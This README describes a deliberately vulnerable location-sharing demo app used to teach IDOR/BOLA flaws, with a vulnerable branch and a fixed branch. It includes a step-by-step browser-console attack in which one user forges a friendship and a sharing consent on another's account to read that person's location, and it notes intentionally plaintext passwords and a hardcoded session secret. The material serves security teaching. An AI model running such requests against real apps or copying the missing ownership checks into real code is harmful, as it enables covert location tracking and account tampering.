# GeoTrace &mdash; IDOR/BOLA & privilege escalation demo

A tiny Life360-style location-sharing app, built in two versions on two
branches so you can flip between them live in a demo:

- **`main`** &mdash; vulnerable build, for showing the attacks
- **`fixed`** &mdash; same app, with ownership checks added, for showing the fix

Stack: Node + Express + Socket.IO on the backend, plain HTML/JS + Leaflet on
the frontend, an in-memory/JSON-file store standing in for the Neon/Postgres
DB (swap `server/db.js` for a real Postgres client later &mdash; every
function in it returns plain JS objects, nothing else depends on storage).

## Setup

```
npm install
npm run seed      # creates data.json with demo accounts
npm start          # http://localhost:3000
```

Demo accounts (seeded by `npm run seed`):

| username | password | role  | note |
|----------|----------|-------|------|
| alice    | alicepw  | user  | victim |
| bob      | bobpw    | user  | attacker |
| carol    | carolpw  | user  | bystander |
| root     | rootpw   | admin | the role Bob will escalate into |

Open two browser profiles (or one normal + one incognito) and log in as
`alice` in one and `bob` in the other to role-play victim/attacker, or just
drive the attacks with `curl`/devtools as shown below &mdash; that's actually
closer to how a real attacker would do it, since the UI itself never sends
someone else's id.

## How the app works

- Log in (`login.html`) &mdash; plain username/password check against the
  users table, no external auth provider.
- Search for friends (`search.html`) and add them.
- Your profile (`profile.html`) lists your friends and lets you toggle,
  per-friend, whether you share your live location with them. A "Start
  sharing" button uses `navigator.geolocation.watchPosition` and streams
  your coordinates over a Socket.IO room named `location-<yourId>`.
- Viewing a friend's page (`view.html?id=...`) offers a "View live location"
  button, which (if that friend has shared with you) fetches their last
  known position and joins their Socket.IO room for live updates on a
  Leaflet map.

Every one of those actions is implemented as a normal REST call that takes
the acting user's id from the **URL path or request body**, e.g.
`POST /api/users/:id/friends`, `POST /api/users/:id/share`. On `main`, two
of those routes check that *someone* is logged in, but never check that the
id in the URL matches the id of the session making the call. That's the
bug, and it's the same shape as most real-world BOLA findings: a
correctly-written feature, with one missing comparison.

Importantly, the *read* side (`GET /api/users/:id/location`, and the
Socket.IO `join-location` handler) is **not** the vulnerability on either
branch &mdash; both correctly enforce the real business rule (you must be
the owner, or be both a friend of theirs and in their `sharingWith` list)
even on `main`. A true stranger who never touches Alice's account at all
is refused, and so is Bob if he's only done one of the two steps below.
The vulnerability is narrowly that the two *write* endpoints
(`/friends`, `/share`) let an attacker forge both halves of that rule
using someone else's id, so the honest-looking check on the read side ends
up being satisfied by forged data instead of a real friendship and a real
consent click.

Other notes:
- Passwords are stored and compared in plaintext on purpose, to keep the
  demo minimal &mdash; call this out separately from the IDOR/BOLA findings,
  it's a different vulnerability class (improper credential storage) and a
  real fix would hash with bcrypt/argon2.
- Session cookies are the unsigned default from `express-session` with a
  hardcoded secret; fine for a local demo, not for anything deployed.
- The in-memory/JSON store is a stand-in for Neon Postgres; swapping it out
  doesn't touch the vulnerability or the fix, since the bug lives entirely
  in the route handlers, not the storage layer.

Attack:
On a regular window, login as Alice. On an incognito, log in as Bob.

Paste in Bob's console:
```
fetch('/api/users/1/location', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```
Expect: `{error: "This user has not shared their location with you"}`

Still in Bob's console: (notice the `1` in the URL is Alkice's ID, not Bob's)
```
fetch('/api/users/1/friends', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'same-origin',
  body: JSON.stringify({ friendId: 2 })
}).then(r => r.json()).then(console.log)
```
Expect: Alice’s full record back, now showing `"friends":[2]`

Check that it's still not enough on its own:
```
fetch('/api/users/1/location', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```
Expect: still the "not shared" error

Force the share-toggle:
```
fetch('/api/users/1/share', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'same-origin',
  body: JSON.stringify({ friendId: 2, share: true })
}).then(r => r.json()).then(console.log)
```
Expect: Alice’s record now showing `"sharingWith":[2]`

Read Alice's location:
```
fetch('/api/users/1/location', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```
Expect: `{lat: ..., lng: ..., locationOn: false}`

